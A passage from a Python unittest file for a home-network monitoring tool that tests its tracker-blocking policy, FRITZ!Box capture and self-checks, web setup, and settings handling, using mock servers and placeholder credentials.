        e.on_dns(T0 + 60, tv, "rtb-config.samsungads.com", [])
        e.on_dns(T0 + 60, tv, "rtb-config.samsungads.com", ["0.0.0.0"])
        e.on_dns(T0 + 61, tv, "rtb-config.samsungads.com", [], blocked=True)  # AdGuard's query log
        e.flush(T0 + 70)
        self.assertIsNone(self.app.store.one("SELECT * FROM alert WHERE rule='tracker'"))
        self.track(T0 + 120)  # not blocked: the TV connects
        self.assertEqual(self.alert()["rule"], "tracker")

    def test_monitor_never_acts(self):
        self.app.store.set("rules", {"tracker": {"action": "block"}})
        self.track(T0 + 60)
        self.assertEqual(self.alert()["state"], "new")
        with self.assertRaises(PolicyError):
            self.app.policy.block(self.dev, None, 5, "ui")
        self.assertEqual((self.fake.calls, self.app.policy.jobs.qsize()), ([], 0))

    def test_switch_to_action_proposes_but_does_not_block(self):
        self.app.store.set("rules", {"tracker": {"action": "block"}})
        self.track(T0 + 60)
        self.app.policy.set_mode("action")
        self.assertEqual(self.alert()["state"], "open")
        self.assertEqual(self.fake.calls, [])

    def test_ask_then_block_expire_and_reblock(self):
        p = self.app.policy
        p.set_mode("action")
        self.track(T0 + 60)
        self.assertEqual(self.alert()["state"], "open")
        p.decide(self.alert()["id"], True, 60)
        self.assertEqual(self.fake.calls, [("192.168.178.60", "log.samsungacr.com", True)])
        p.tick(time.time() + 3601)
        self.assertEqual(self.fake.calls[-1], ("192.168.178.60", "log.samsungacr.com", False))
        self.track(T0 + 8000)
        self.assertEqual(self.alert()["state"], "open")

    def test_automatic_and_back_to_monitor(self):
        p = self.app.policy
        p.set_mode("action")
        self.app.store.set("rules", {"tracker": {"action": "block"}})
        self.track(T0 + 60)
        p.work()
        self.assertEqual(self.alert()["state"], "blocked")
        p.block(self.dev, None, None, "ui")
        p.set_mode("monitor")
        self.assertEqual(p.active(), [])
        self.assertEqual([c[2] for c in self.fake.calls], [True, True, False, False])

    def test_protected_and_brake(self):
        p = self.app.policy
        p.set_mode("action")
        self.app.store.set("rules", {"tracker": {"action": "block"}, "upload": {"action": "block"}})
        self.app.store.x("UPDATE device SET protected=1")
        dev = self.app.store.one("SELECT * FROM device")
        self.app.rules._alert("upload", dev, None, "x", T0 + 60)
        self.assertEqual((self.alert()["state"], p.jobs.qsize()), ("new", 0))
        with self.assertRaises(PolicyError):
            p.block(self.dev, None, 5, "ui")
        p.block(self.dev, "ads.example", 5, "ui")  # a domain is not the device
        self.app.store.x("UPDATE device SET protected=0")
        for i in range(8):
            self.w.talk(T0 + 100 + i, 60, f"{'abcdefgh'[i]}.samsungacr.com", 1, 1)
        self.app.engine.flush(T0 + 120)
        self.assertEqual(p.jobs.qsize(), 5)

    def test_failed_release_is_retried(self):
        p = self.app.policy
        p.set_mode("action")
        bid = p.block(self.dev, None, None, "ui")
        self.fake.fail = True
        self.assertFalse(p.release(bid))
        self.assertEqual(p.active()[0]["state"], "error")
        self.fake.fail = False
        p.tick(time.time())
        self.assertEqual(p.active(), [])


    def test_domains_are_blocked_for_everybody_and_in_every_module(self):
        p, second = self.app.policy, with_fake(self.app)
        second.name = "second"
        p.set_mode("action")
        self.app.store.x("INSERT INTO device(id,key,ip4,category,first_seen,last_seen,learn_until) VALUES(99,'k','192.168.178.99','tv',0,0,0)")
        bid = p.block(self.dev, "ads.example", 60, "ui")
        self.assertEqual((len(self.fake.calls), len(second.calls)), (1, 1))
        self.assertTrue(p.is_blocked(99, "ads.example"))
        self.fake.block_domain = mock.Mock(side_effect=OSError("weg"))
        p.block(99, "b.example", 60, "ui")  # one of two is enough
        self.assertEqual(p.domains(), {"ads.example", "b.example"})
        self.assertFalse(p.release(bid))  # still blocked in one of them: stays and is retried
        del self.fake.block_domain
        self.assertTrue(p.release(bid))
        self.app.modules.clear()  # all modules switched off: nothing is left that blocks
        p.set_mode("monitor")
        self.assertEqual(p.active(), [])

    def test_only_list_based_rules_block_a_domain_by_themselves(self):
        self.app.policy.set_mode("action")
        self.app.store.set("rules", {"strict_list": {"action": "block"}})
        dev = self.app.store.one("SELECT * FROM device")
        self.app.rules._alert("strict_list", dev, "bank.example", "x", T0 + 60)
        self.assertEqual((self.alert()["state"], self.app.policy.jobs.qsize()), ("open", 0))

    def test_switch_for_whole_devices(self):
        p, dev = self.app.policy, self.app.store.one("SELECT * FROM device")
        p.set_mode("action")
        bid = p.block(self.dev, None, None, "ui")
        p.set_device_block(False)
        self.assertEqual(len(p.active()), 1)  # a block from before stays
        self.assertTrue(p.release(bid))
        self.assertIsNone(p.blocker(None))
        with self.assertRaises(PolicyError):
            p.block(self.dev, None, None, "ui")
        self.app.rules._alert("malware_pattern", dev, None, "x", T0 + 60)
        self.assertEqual(self.alert()["state"], "new")
        self.assertIn("ausgeschaltet", de(self.alert()["note"]))
        p.set_device_block(True)
        self.assertEqual(self.alert()["state"], "open")
        p.set_device_block(False)
        self.assertEqual(self.alert()["state"], "new")

    def test_second_proposal_for_the_same_target(self):
        p, dev = self.app.policy, self.app.store.one("SELECT * FROM device")
        p.set_mode("action")
        ids = []
        for rule in ("threat", "tracker"):
            self.app.rules._alert(rule, dev, "x.example", "x", T0 + 60)
            ids.append(self.alert()["id"])
        p.decide(ids[0], True, 5)
        p.decide(ids[1], True, 60)
        self.assertEqual(self.alert()["state"], "blocked")
        [b] = p.active()
        self.assertGreater(b["until"], time.time() + 3000)  # the longer one counts

    def test_blocks_per_device_from_before(self):
        from cyberhomeguard.policy import Policy
        for dev, until in ((1, 100), (2, None), (3, 200)):
            self.app.store.x("INSERT INTO block(created,until,device_id,domain,module,ip,origin,reason,state) "
                             "VALUES(0,?,?,'a.example','adguard','','ui','','active')", until, dev)
        [b] = Policy(self.app.store).active()
        self.assertEqual((b["device_id"], b["until"]), (2, None))


class FritzBox(unittest.TestCase):
    def setUp(self):
        self.srv = mocks.serve(mocks.Fritz, password="geheim€ä", disallow={}, hold=threading.Event(), stream=b"",
                                wan={"Received": 2 ** 32 - 1000, "Sent": 0})
        w = []

        class Rec:
            def packet(self, ts, data, size, link):
                w.append((time.time(), data))
        sim.World(Rec()).talk(0, 60, "www.netflix.com", .0005, .0005)
        self.srv.stream = sim.pcap(w, modified=True)
        port = self.srv.server_address[1]
        self.cfg = {"fritzbox": {"host": f"127.0.0.1:{port}", "tr064_port": port, "user": "u", "password": "geheim€ä",
                                 "interface": "2-0"}}

    def tearDown(self):
        self.srv.hold.set()
        self.srv.shutdown()

    def test_bare_host(self):
        for given, want in (("fritz.box", "fritz.box"), ("http://192.168.178.1", "192.168.178.1"), ("a:81", "a"),
                            ("http://a:81/x", "a"), ("[fd00::1]:80", "fd00::1"), ("fd00::1", "fd00::1"), (None, "")):
            self.assertEqual(net.bare_host(given), want)

    def test_leftovers_of_the_https_option(self):
        """0.9.11 could ask the box over HTTPS. Who had that on must get a working connection after the update."""
        fb = self.cfg["fritzbox"]
        app = make({"fritzbox": {**fb, "https": True, "host": "https://" + fb["host"]}})  # config.toml
        app.cfg = config.apply_overlay(app.cfg, {"module.fritzbox.https": True, "module.fritzbox.snaplen": 512})
        self.assertEqual(app.cfg["module"]["fritzbox"]["snaplen"], 512)
        self.assertEqual(len(app.modules[0].client.hosts()), 2)
        self.assertTrue(app.modules[0].client.login())

    def test_md5_login(self):
        self.assertEqual(login_response("1234567z", "äbc"), "1234567z-9e224a41eeefa284df7bb0f26c2913e2")

    def test_capture_hosts_and_block(self):
        app = make(self.cfg)
        m = app.modules[0]
        m.start()
        wait(lambda: m.ready and app.engine.stats["packets"] >= 6)
        app.engine.flush(time.time() + 10)
        self.assertEqual(app.store.one("SELECT host FROM target WHERE up>0")["host"], "www.netflix.com")
        dev = app.store.one("SELECT * FROM device")
        self.assertEqual((dev["hostname"], dev["category"]), ("Samsung-TV", "tv"))
        # the host list says which devices have no internet in the box
        self.assertEqual((app.registry.cut_off(dev), app.registry.cut_off({"key": "02:00:00:00:01:0a"})), (False, True))
        app.policy.set_mode("action")
        app.policy.set_device_block(True)
        bid = app.policy.block(dev["id"], None, 10, "ui")
        self.assertEqual(self.srv.disallow, {"192.168.178.60": "1"})
        app.policy.release(bid)
        self.assertEqual(self.srv.disallow, {"192.168.178.60": "0"})
        self.srv.disallow["192.168.178.60"] = "1"  # blocked by the user himself: hands off
        with self.assertRaises(PolicyError):
            app.policy.block(dev["id"], None, 10, "ui")
        m.stop()

    def test_capture_recovers(self):
        """The box ends the capture: wait briefly, log in again, carry on."""
        app = make(self.cfg)
        m = app.modules[0]
        self.srv.hold.set()  # every connection ends after the packets available
        waits = []
        m.stopping.wait = lambda s=None: waits.append(s) or time.sleep(.05)
        threading.Thread(target=m._capture_loop, daemon=True).start()
        wait(lambda: app.engine.stats["packets"] >= 20)
        m.stopping.set()
        self.assertLessEqual(max(waits), 60)

    def test_orphan_is_stopped(self):
        for busy, expect in (("wan", ["wan"]), ("irgendwas", ["wan", "stopall"])):
            self.srv.busy, self.srv.stops = busy, []
            app = make(self.cfg)
            m = app.modules[0]
            threading.Thread(target=m._capture_loop, daemon=True).start()
            wait(lambda: app.engine.stats["packets"] >= 6 and m.running and m.active == "2-0", 12)
            self.assertEqual(self.srv.stops, expect)
            m.stop()

    def test_failed_login_is_not_hammered(self):
        self.cfg["fritzbox"]["password"] = "wrong_protocol"
        self.srv.stops = []
        m = make(self.cfg).modules[0]
        waits = []
        m.stopping.wait = lambda s=None: waits.append(s) or time.sleep(.02)
        threading.Thread(target=m._capture_loop, daemon=True).start()
        wait(lambda: len(waits) > 3)
        m.stopping.set()
        self.assertGreaterEqual(min(waits), 30)
        self.assertEqual(self.srv.stops, [])

    def test_hard_block_uses_fallback(self):
        for busy, stops in (("hart", ["wan", "stopall"]), ("kopf", [])):
            self.srv.busy, self.srv.stops, self.srv.ifaces = busy, [], ["2-0", "3-0"]
            app = make(self.cfg)
            m = app.modules[0]
            threading.Thread(target=m._capture_loop, daemon=True).start()
            wait(lambda: m.running and m.active == "3-0" and m.capture_state["k"] == "fb.running_fallback", 12)
            self.assertEqual(self.srv.stops, stops)
            m.stop()

    def test_fallback_can_be_turned_off(self):
        self.srv.busy, self.srv.stops, self.srv.ifaces = "kopf", [], ["2-0", "3-0"]
        cfg = copy.deepcopy(self.cfg)
        cfg["fritzbox"]["fallback_interface"] = ""
        m = make(cfg).modules[0]
        tried = []
        real = m._attempt
        m._attempt = lambda iface, limit=None: tried.append(iface) or real(iface, limit)
        m.stopping.wait = lambda s=None: time.sleep(.02)
        threading.Thread(target=m._capture_loop, daemon=True).start()
        wait(lambda: len(tried) >= 3)
        m.stopping.set()
        self.assertEqual(set(tried), {"2-0"})
        self.assertEqual(m.capture_state["p"]["why"]["k"], "fb.why.aborts")
        self.assertEqual(m.capture_state["p"]["why"]["p"]["iface"], "2-0")  # the own interface, not the fallback

    def test_own_downloads_are_no_feedback(self):
        """A machine that downloads a lot itself (e.g. a scraper) must not count as the capture capturing itself."""
        for src, sport, feedback in (("93.184.216.34", 443, False), ("127.0.0.1", 80, True)):
            app = make({**self.cfg, "fritzbox": {**self.cfg["fritzbox"], "interface": "1-lan"}})
            me = next(a for a in app.nets.own if "." in a)
            now = time.time()
            pkts = [(now + i / 1000, sim.tcp(sim.ROUTER, b"\x02\0\0\0\1\x99", src, sport, me, 50000, b"x" * 1400,
                                             seq=1 + i * 1400)) for i in range(4000)]
            self.srv.stream, self.srv.ifaces = sim.pcap(pkts), ["1-lan", "3-0"]
            m = app.modules[0]
            got, why = m._attempt("1-lan")
            self.assertEqual((why["k"] == "fb.why.feedback", m.interface), (feedback, "1-lan"), src)

    def test_diagnose(self):
        from cyberhomeguard import diagnose
        cfg = {"module": self.cfg}
        diagnose.others, old = lambda: [], diagnose.others
        self.addCleanup(setattr, diagnose, "others", old)
        self.srv.hold.set()
        for busy, text in (("kopf", "only the file header, BOX ABORTS"), ("hart", "empty answer")):
            self.srv.busy, lines = busy, []
            self.assertEqual(diagnose.run(cfg, lines.append, .2, 1, 0), 1)
            self.assertIn(text, "\n".join(lines))
            self.assertNotIn("netflix", "\n".join(lines))
            self.assertNotIn(mocks.SID, "\n".join(lines))

    def test_stop_is_quick_and_busy_is_explained(self):
        app = make(self.cfg)
        m = app.modules[0]
        m.start()
        wait(lambda: app.engine.stats["packets"] >= 6)
        t0 = time.time()
        m.stop()
        self.assertLess(time.time() - t0, 1)
        self.assertEqual(self.srv.stops, ["wan"])
        self.srv.stream = b""
        self.srv.hold.set()
        app2 = make(self.cfg)
        with self.assertRaisesRegex(Exception, "another capture"):
            app2.modules[0]._capture()

    def test_wrong_password(self):
        self.cfg["fritzbox"]["password"] = "wrong_protocol"
        app = make(self.cfg)
        with self.assertRaisesRegex(Exception, "login rejected"):
            app.modules[0].client.login()

    def probe(self, down, up):
        """The capture contains 14000 bytes downloaded and 2800 uploaded; down and up were transferred."""
        peer = "104.16.1.1"
        big = [(0, sim.tcp(sim.ROUTER, TV, peer, 443, "192.168.178.60", 5, b"x" * 1346))] * 10 \
            + [(0, sim.tcp(TV, sim.ROUTER, "192.168.178.60", 5, peer, 443, b"x" * 1346))] * 2
        self.srv.stream += sim.pcap(big, modified=True)[24:]
        self.srv.hold.set()
        lines = []
        cfg = {"module": self.cfg, "network": {"local_nets": []}}
        code = probe.run(cfg, .3, lines.append, lambda: ({peer}, down, up, (50, 10)))
        text = "\n".join(lines)
        self.assertNotIn("netflix", text)
        self.assertNotIn("geheim", text)
        self.assertIn('interface = "2-0"', text)
        return code, text

    def test_probe_complete(self):
        code, text = self.probe(14000, 2800)
        self.assertEqual(code, 0, text)
        self.assertIn("The capture is complete", text)

    def test_probe_finds_accelerated_traffic(self):
        code, text = self.probe(400000, 50000)
        self.assertEqual(code, 1)
        self.assertIn("packet acceleration inactive", text)

    def checked(self, arrived, until=100):
        """FRITZ!Box module whose self check sees `arrived` of 10 MB, the last of it at `until` % of the download's
        duration (None: the test server cannot be reached)."""
        app = make(self.cfg)
        m, sent = app.modules[0], []
        app.message = lambda s, t: sent.append((de_ref(s), de_ref(t)))
        m.running, m.active, m.check_wait = True, m.interface, 0
        m.load = lambda: 0.3

        def download(engine):
            if arrived is None:
                raise OSError("unreachable")
            start = time.time() - 4
            engine.stats["watched"], engine.watch_last, engine.lag = arrived, start + 4 * until / 100, 0
            return start, start + 4, 10_000_000
        m.download = download
        return app, m, sent

    def low_coverage(self, app, m):
        m._check_coverage()
        for _ in range(2):
            self.srv.wan["Received"] += 200_000_000
            app.engine.stats["bytes"] += 8_000_000
            m._check_coverage()

    def test_self_check_finds_packet_acceleration(self):
        app, m, sent = self.checked(1_200_000, until=5)  # the start of the connection, then nothing more
        self.low_coverage(app, m)
        self.assertEqual((m.check, m.check_pct), ("on", 12))
        self.assertEqual([s for s, _ in sent], ["FRITZ!Box: Paketbeschleunigung ist an"])  # no second mail about it
        self.assertIn("Hilfe und Info", sent[0][1])
        self.assertEqual(app.engine.watch, set())

    def test_self_check_complete_means_nothing_to_do(self):
        app, m, sent = self.checked(9_900_000)
        self.low_coverage(app, m)
        self.assertEqual((m.check, m.coverage, sent), ("ok", 4, []))  # VPN, guest network: no mail
        self.assertIn("Mitschnitt geprüft", de_ref(m.status))

    def repeat(self, m):
        """The repeat of a self check that lost packets, ten minutes later."""
        self.assertTrue(m._confirm)
        self.assertAlmostEqual(m._check_due, time.time() + 600, delta=5)
        m._check_due = time.time() - 1
        m._run_check()

    def test_lost_packets_once_are_no_reason_for_a_mail(self):
        # Reported: 9 of 11 self checks complete, two lost packets (36 %, 20 %) at single moments
        app, m, sent = self.checked(2_000_000, until=98)
        self.low_coverage(app, m)
        self.assertEqual((m.check, sent), (None, []))  # not yet: repeated in 10 minutes
        m.download = self.checked(9_900_000)[1].download
        self.repeat(m)
        self.assertEqual((m.check, m._confirm, sent), ("ok", False, []))

    def test_lost_packets_are_no_packet_acceleration(self):
        # Reported from a 7530 with acceleration off: only part of a fast download arrived, but until its end
        app, m, sent = self.checked(1_500_000, until=98)
        self.low_coverage(app, m)
        self.repeat(m)
        self.assertEqual((m.check, m.check_pct), ("lossy", 15))
        self.assertNotIn("FRITZ!Box: Paketbeschleunigung ist an", [s for s, _ in sent])

    def test_self_check_without_any_packet_gives_no_verdict(self):
        app, m, sent = self.checked(0)
        m._check_due = 0
        m._run_check()
        self.assertIsNone(m.check)

    def test_self_check_lossy(self):
        app, m, sent = self.checked(6_000_000)
        self.low_coverage(app, m)
        self.assertEqual(sent, [])
        self.repeat(m)
        self.assertEqual(m.check, "lossy")
        self.assertIn("nur 60 %", de_ref(m.coverage_why))
        self.assertEqual([x for x, _ in sent], ["Hinweis: Mitschnitt nicht vollständig"])

    def test_coverage_mail_at_most_once_a_week(self):
        # Reported: about 10 mails in one day, the share wobbled around 60 % (55 % seen, test: 20 %)
        app, m, sent = self.checked(2_000_000, until=98)
        self.low_coverage(app, m)
        self.repeat(m)
        self.assertEqual([x for x, _ in sent], ["Hinweis: Mitschnitt nicht vollständig"])
        self.assertIn("höchstens einmal pro Woche", sent[0][1])
        self.assertIn("„Mitgeschnittene Bytes pro Paket“ auf 512", sent[0][1])

        def share(pct):
            self.srv.wan["Received"] += 200_000_000
            app.engine.stats["bytes"] += 2_000_000 * pct
            m._check_coverage()
        for pct in (65, 55, 70, 58, 80, 50, 62, 54):  # 80 % ends the low phase, 50 % starts a new one
            share(pct)
        self.assertEqual(len(sent), 1)  # not again within a week
        self.assertTrue(m._low)
        m._low, m._wan, m._sum = False, None, [0, 0, 0]  # restart of the service: only the database stays
        m._check_coverage()
        for pct in (50, 50):
            share(pct)
        self.assertEqual(len(sent), 1)  # also not after a restart
        app.store.set("fb_mailed", {k: v - 8 * 86400 for k, v in app.store.get("fb_mailed").items()})  # a week later
        m._low = False
        for pct in (50, 50):
            share(pct)
        self.assertEqual(len(sent), 2)

    def test_busy_computer_is_named_as_the_cause(self):
        app, m, sent = self.checked(2_000_000, until=98)
        m.load = lambda: 1.8
        with self.assertLogs("fritzbox", "INFO") as logs:
            self.low_coverage(app, m)
            self.repeat(m)
        self.assertTrue(m.check_busy)
        self.assertTrue(any("load 1.8 per core (lossy)" in x for x in logs.output))
        self.assertIn("Dieser Rechner ist stark ausgelastet", sent[0][1])
        self.assertNotIn("512", sent[0][1])

    def test_restart_of_the_box_triggers_a_check(self):
        app, m, sent = self.checked(9_900_000)
        self.srv.uptime = 500000
        m._check_coverage()
        self.assertIsNone(m._check_due)
        self.srv.uptime = 30
        m._check_coverage()
        self.assertAlmostEqual(m._check_due, time.time() + 300, delta=5)
        m._check_due = time.time() - 1
        m._check_coverage()
        self.assertEqual((m.check, m._check_due), ("ok", None))

    def test_coverage_warning(self):
        app, m, sent = self.checked(None)
        sent = []
        app.message = lambda s, t: sent.append(s)
        m._check_coverage()
        self.srv.wan = {"Received": 200_000_000 - 1000, "Sent": 0}  # including a 32-bit wrap-around
        app.engine.stats["bytes"] += 190_000_000
        m._check_coverage()
        self.assertEqual((m.coverage, sent), (95, []))
        for _ in range(2):
            self.srv.wan["Received"] += 200_000_000
            app.engine.stats["bytes"] += 8_000_000
            m._check_coverage()
        self.assertEqual((m.coverage, [de_ref(x) for x in sent]), (4, ["Hinweis: Mitschnitt nicht vollständig"]))
        self.assertIn("Paketbeschleunigung", de_ref(m.coverage_why))
        self.srv.wan["Received"] += 200_000_000
        app.engine.stats["unassigned"] += 150_000_000
        m._check_coverage()
        self.assertIn("Weitere 75 % lassen sich keinem Gerät zuordnen", de_ref(m.coverage_why))


class Setup(unittest.TestCase):
    """First setup in the browser and settings from the web interface."""
    def setUp(self):
        from cyberhomeguard.web import Server
        self.fritz = mocks.serve(mocks.Fritz, password="geheim€ä", disallow={}, hold=threading.Event(), stream=b"",
                                 wan={"Received": 0, "Sent": 0})
        self.app = make()
        self.restarts = []
        self.app.restart_hook = lambda: self.restarts.append(1)
        self.srv = Server(self.app)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.op = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor())

    def tearDown(self):
        self.srv.shutdown()
        self.srv.server_close()
        self.fritz.hold.set()
        self.fritz.shutdown()

    def req(self, *a, **k):
        return Web.req(self, *a, **k)

    def set_up(self):
        from cyberhomeguard.web import setup_code
        return self.req("/api/setup", {"code": setup_code(self.app), "password": "ein-gutes-passwort", "language": "de"})

    def test_client_that_hangs_up_leaves_no_traceback(self):
        err = io.StringIO()
        with contextlib.redirect_stderr(err), self.assertLogs("web", "DEBUG") as logs:
            s = socket.create_connection(self.srv.server_address)
            s.sendall(b"GET /health HTTP/1.1\r\nHost: x\r\n\r\n")
            s.recv(1)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))  # close with a reset
            s.close()
            wait(lambda: any("hung up" in x for x in logs.output))
            try:
                raise ValueError("real error")
            except ValueError:
                self.srv.handle_error(None, ("192.0.2.1", 1))
        self.assertEqual(err.getvalue(), "")
        self.assertIn("real error", logs.output[-1])  # everything else still shows up

    def test_first_setup_with_the_code(self):
        from cyberhomeguard.web import setup_code
        self.assertEqual(self.req("/api/status"), (401, {"error": "Bitte anmelden", "configured": False}))
        code = setup_code(self.app)
        self.assertRegex(code, r"^\d{4}-\d{4}$")
        self.assertEqual(setup_code(self.app), code)  # stays the same until used
        self.assertEqual(self.req("/api/setup", {"code": "0000-0000", "password": "ein-gutes-passwort"})[0], 403)
        self.assertEqual(self.req("/api/setup", {"code": code, "password": "kurz"})[0], 400)
        self.assertEqual(self.req("/api/setup", {"code": code.replace("-", " "), "password": "ein-gutes-passwort",
                                                 "language": "de"})[0], 200)
        code_now, status = self.req("/api/status")
        self.assertEqual((code_now, status["setup"]), (200, "running"))
        self.assertEqual((self.app.lang, self.app.store.get("config")), ("de", {"general.language": "de"}))
        self.assertIsNone(setup_code(self.app))
        self.assertEqual(self.req("/api/setup", {"code": code, "password": "noch-ein-passwort"})[0], 409)
        self.assertEqual(self.req("/api/setupdone", {})[0], 200)
        self.assertEqual(self.req("/api/status")[1]["setup"], "done")

    def test_setup_code_is_not_guessable_quickly(self):
        codes = [self.req("/api/setup", {"code": f"{i:08d}", "password": "ein-gutes-passwort"})[0] for i in range(7)]
        self.assertEqual(codes[-1], 429)

    def test_settings_are_saved_and_secrets_stay_hidden(self):
        self.set_up()
        port = self.fritz.server_address[1]
        values = {"module.fritzbox.host": f"127.0.0.1:{port}", "module.fritzbox.user": "u",
                  "module.fritzbox.password": "geheim€ä", "module.mail.enabled": True, "module.mail.port": 465}
        # incomplete: refused, otherwise the service would not come up again
        self.assertEqual(self.req("/api/config", {"values": values})[0], 400)
        self.assertEqual(self.req("/api/config", {"values": {"module.adguard.enabled": True, "module.adguard.url": "adguard"}})[0], 400)
        self.assertEqual(self.app.store.get("config"), {"general.language": "de"})
        values.update({"module.mail.server": "mail.example.org", "module.mail.from": "a@example.org", "module.mail.to": "b@example.org"})
        self.assertEqual(self.req("/api/config", {"values": values}), (200, {"restart": True}))
        self.assertEqual(self.restarts, [1])
        cfg = self.req("/api/config")[1]
        field = {f["path"]: f for sec in cfg["sections"] for f in sec["fields"]}
        self.assertEqual(field["module.fritzbox.password"], {"path": "module.fritzbox.password", "type": "secret",
                                                            "value": "", "set": True})
        self.assertEqual((field["module.mail.port"]["value"], field["module.mail.enabled"]["value"]), (465, True))
        self.assertNotIn("geheim", json.dumps(cfg))
        # an empty password field keeps the password
        self.req("/api/config", {"values": {"module.fritzbox.password": "", "module.fritzbox.user": "u2"}})
        overlay = self.app.store.get("config")
        self.assertEqual((overlay["module.fritzbox.password"], overlay["module.fritzbox.user"]), ("geheim€ä", "u2"))
        # after the restart the new settings count, on top of config.toml
        app = App(self.app.file_cfg, ":memory:")
        app.store.set("config", overlay)
        merged = config.apply_overlay(self.app.file_cfg, overlay)
        self.assertEqual((merged["module"]["fritzbox"]["user"], merged["module"]["mail"]["port"]), ("u2", 465))
        for bad in ({"module.mail.port": 0}, {"module.mail.port": "587"}, {"general.report": "hourly"},
                    {"module.fritzbox.host": "a\nb"}, {"general.data_dir": "/tmp"}, {}):
            self.assertEqual(self.req("/api/config", {"values": bad})[0], 400, bad)

    def test_fallback_interface_can_be_set_and_emptied(self):
        from cyberhomeguard.module.fritzbox import FritzBox as Module
        self.set_up()

        def shown():
            return next(f["value"] for sec in self.req("/api/config")[1]["sections"] for f in sec["fields"]
                        if f["path"] == "module.fritzbox.fallback_interface")

        def used():  # what the module really does after the restart
            cfg = config.apply_overlay(self.app.file_cfg, self.app.store.get("config", {}))
            return Module("fritzbox", cfg["module"].get("fritzbox", {}), self.app).fallback
        self.assertEqual((shown(), used()), ("3-0", "3-0"))  # never set: the form shows what applies
        for typed, value in (("2-0", "2-0"), ("  ", ""), ("", "")):  # empty is a value here: no fallback
            self.assertEqual(self.req("/api/config", {"values": {"module.fritzbox.fallback_interface": typed}})[0], 200)
            self.assertEqual((shown(), used()), (value, value))

    def test_overlay_applies_when_starting(self):
        cfg = copy.deepcopy(config.DEFAULTS)
        cfg["general"].update(data_dir=tempfile.mkdtemp(), report="off")
        cfg["module"]["mail"] = {"enabled": False, "server": "alt", "from": "a@b", "to": "c@d", "password_file": "/x"}
        db = cfg["general"]["data_dir"] + "/t.db"
        App(cfg, db).store.set("config", {"module.mail.enabled": True, "module.mail.server": "neu",
                                          "module.mail.password": "pw", "general.report": "daily"})
        app = App(cfg, db)
        mail = app.cfg["module"]["mail"]
        self.assertEqual((mail["enabled"], mail["server"], mail["password"], "password_file" in mail),
                         (True, "neu", "pw", False))
        self.assertEqual(app.cfg["general"]["report"], "daily")
        self.assertEqual([m.name for m in app.modules if m.name == "mail"], ["mail"])
        self.assertEqual(cfg["module"]["mail"]["server"], "alt")  # config.toml itself stays as it is

    def test_check_the_fritzbox_and_send_a_test_mail(self):
        self.set_up()
        port = self.fritz.server_address[1]
        self.app.cfg["module"]["fritzbox"] = {"tr064_port": port}
        ok = self.req("/api/fritzcheck", {"values": {"module.fritzbox.host": f"127.0.0.1:{port}",
                                                     "module.fritzbox.user": "u", "module.fritzbox.password": "geheim€ä"}})
        self.assertEqual(ok, (200, {"model": "FRITZ!Box Test", "version": "8.50", "devices": 2}))
        self.app.cfg["module"]["fritzbox"] = {"host": f"127.0.0.1:{port}", "tr064_port": port}
        code, err = self.req("/api/fritzcheck", {"values": {"module.fritzbox.user": "u",
                                                            "module.fritzbox.password": "falsch"}})
        self.assertEqual(code, 502)
        self.assertIn("Keine Verbindung zur FRITZ!Box", err["error"])
        smtp = mocks.Smtp()
        mail = {"module.mail.server": "127.0.0.1", "module.mail.port": smtp.server_address[1],
                "module.mail.encryption": "none", "module.mail.from": "chg@example.org", "module.mail.to": "ich@example.org"}
        self.assertEqual(self.req("/api/testmail", {"values": mail})[0], 200)
        self.assertIn(b"Testnachricht", smtp.mails[0])
        self.assertEqual(self.req("/api/testmail", {"values": {"module.mail.server": "x"}})[0], 400)
        smtp.shutdown()

    def test_fritzbox_test_from_the_interface(self):
        self.set_up()
        lines = ["Login                  ok", 'Recommendation: interface = "1-lan"', "The capture is complete."]
        release = threading.Event()

        def run(cfg, out):
            for line in lines[:2]:
                out(line)
            release.wait(5)
            out(lines[2])
            return 0
        self.app.cfg["module"]["fritzbox"] = {"host": "x"}
        self.app.fritztest_run, self.app.fritztest_pause = run, 0
        state = self.req("/api/fritztest", {})[1]
        self.assertTrue(state["running"])
        wait(lambda: len(self.req("/api/config")[1]["fritztest"]["lines"]) == 2)
        self.assertEqual(self.req("/api/fritztest", {})[1]["running"], True)  # no second test at the same time
        release.set()
        done = wait(lambda: (r := self.req("/api/config")[1]["fritztest"]) and not r["running"] and r)
        self.assertEqual((done["code"], done["interface"], done["acceleration"]), (0, "1-lan", False))
        self.assertEqual(self.restarts, [1])  # capture back on


class FritzFilterList(unittest.TestCase):
    """Blocking through the DNS filter of the FRITZ!Box: a list at our address that the box fetches."""
    def setUp(self):
        from cyberhomeguard.web import Server, hash_password
        self.app = make({"fritzfilter": {"enabled": True}})
        self.app.store.set("password", hash_password("richtig-lang"))
        self.app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "Samsung-TV"},
                                        {"ip": "192.168.178.71", "mac": "02:00:00:00:01:47", "name": "ESP-Sensor"}])
        sim.World(self.app.engine).talk(time.time(), 60, "netflix.com", 0, 0)
        sim.World(self.app.engine).talk(time.time(), 71, "tuya.com", 0, 0)
        self.app.engine.flush(time.time() + 10)
        self.ff = self.app.policy.module("fritzfilter")
        self.ff.ready = True
        self.srv = Server(self.app)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.op = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor())

    def tearDown(self):
        self.srv.shutdown()
        self.srv.server_close()

    def req(self, *a, **k):
        return Web.req(self, *a, **k)

    def get(self, path):
        try:
            with self.op.open(f"http://127.0.0.1:{self.srv.server_address[1]}{path}") as f:
                return f.status, f.read().decode()
        except urllib.error.HTTPError as e:
            return e.code, ""

    def test_which_boxes_have_the_filter(self):
        from cyberhomeguard.module.fritzfilter import fritzos, support
        self.assertEqual(fritzos("164.08.20-12345"), (8, 20))
        cases = [("FRITZ!Box 7530", "164.08.26", "no"), ("FRITZ!Box 7530 AX", "256.08.50", "yes"),
                 ("FRITZ!Box 7530", "164.08.50", "maybe"), ("FRITZ!Box 7590 AX", "8.51", "yes"),
                 ("FRITZ!Box 6690 Cable", "8.50", "yes"), ("FRITZ!Box 7690", "8.20", "no"), ("", "", "no")]
        for model, version, want in cases:
            self.assertEqual(support(model, version), want, (model, version))

    def test_blocks_end_up_in_the_list_the_box_fetches(self):
        p, devs = self.app.policy, {d["hostname"]: d["id"] for d in self.app.store.q("SELECT * FROM device")}
